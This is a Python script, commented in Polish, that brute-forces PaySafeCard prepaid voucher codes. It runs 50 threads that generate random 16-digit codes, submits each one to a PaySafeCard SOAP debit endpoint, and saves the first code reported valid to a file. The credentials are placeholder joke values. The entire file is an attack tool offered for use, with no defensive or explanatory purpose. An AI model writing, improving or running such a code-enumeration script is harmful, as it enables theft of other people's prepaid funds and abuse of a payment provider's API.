import random
import json
import requests
import os
import threading

# Stałe
VALID_VALUE = 4  # Wartość w €
CODE_LENGTH = 16
NUM_THREADS = 50  # Liczba jednoczesnych sprawdzeń kodów

# Konfiguracja API PaySafeCard (trzeba podać prawdziwe dane)
API_URL = "https://soa.paysafecard.com/psc/services/PscService"
USERNAME = "sraka"
PASSWORD = "pupka"

# Flaga do zatrzymania skryptu po znalezieniu kodu
found = False
lock = threading.Lock()  # Blokada, aby uniknąć problemów przy zapisie

def generate_random_code():
    """Generuje losowy kod składający się tylko z cyfr o określonej długości."""
    return ''.join(random.choices('0123456789', k=CODE_LENGTH))

def check_code_validity(code):
    """Sprawdza, czy kod PaySafeCard jest prawidłowy za pomocą API."""
    xml_request = f"""<?xml version="1.0" encoding="UTF-8"?>
    <soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/"
        xmlns:urn="urn:pscservice">
        <soapenv:Body>
            <urn:executeDebit>
                <urn:username>{USERNAME}</urn:username>
                <urn:password>{PASSWORD}</urn:password>
                <urn:mtid>CHECK-{code}</urn:mtid>
                <urn:amount>1.00</urn:amount>
                <urn:currency>EUR</urn:currency>
                <urn:close>0</urn:close>
            </urn:executeDebit>
        </soapenv:Body>
    </soapenv:Envelope>"""

    headers = {'Content-Type': 'text/xml; charset=UTF-8'}
    response = requests.post(API_URL, data=xml_request, headers=headers, timeout=5)

    return "<resultCode>0</resultCode>" in response.text

def save_valid_code(code):
    """Zapisuje znaleziony poprawny kod do pliku .txt."""
    folder_name = "prawidlowe_kody"
    os.makedirs(folder_name, exist_ok=True)  # Tworzy folder, jeśli nie istnieje
    file_path = os.path.join(folder_name, "valid_paysafecard_code.txt")

    with open(file_path, "w") as file:
        file.write(f"✅ Poprawny kod PaySafeCard znaleziony: {code}\n")

    print(f"✅ Zapisano poprawny kod do {file_path}")

def check_codes():
    """Sprawdza kody w osobnych wątkach."""
    global found
    count = 0

    while not found:  # Pętla działa, dopóki nie znajdziemy poprawnego kodu
        code = generate_random_code()
        
        if check_code_validity(code):
            with lock:  # Blokada, aby inne wątki nie nadpisały wyniku
                if not found:
                    found = True
                    print(f"🎉 Znaleziono poprawny kod: {code}")
                    save_valid_code(code)
            break  # Zatrzymanie wątku po znalezieniu poprawnego kodu
        else:
            count += 1
            print(f"❌ ({count}) Nieprawidłowy kod: {code}")

def generate_codes():
    """Uruchamia wiele wątków do sprawdzania kodów jednocześnie."""
    threads = []
    
    for _ in range(NUM_THREADS):  # Tworzy kilka wątków
        thread = threading.Thread(target=check_codes)
        thread.start()
        threads.append(thread)

    for thread in threads:  # Czeka, aż wszystkie wątki zakończą pracę
        thread.join()

if __name__ == "__main__":
    print(f"🔄 Rozpoczynam szybkie sprawdzanie kodów PaySafeCard...")
    generate_codes()
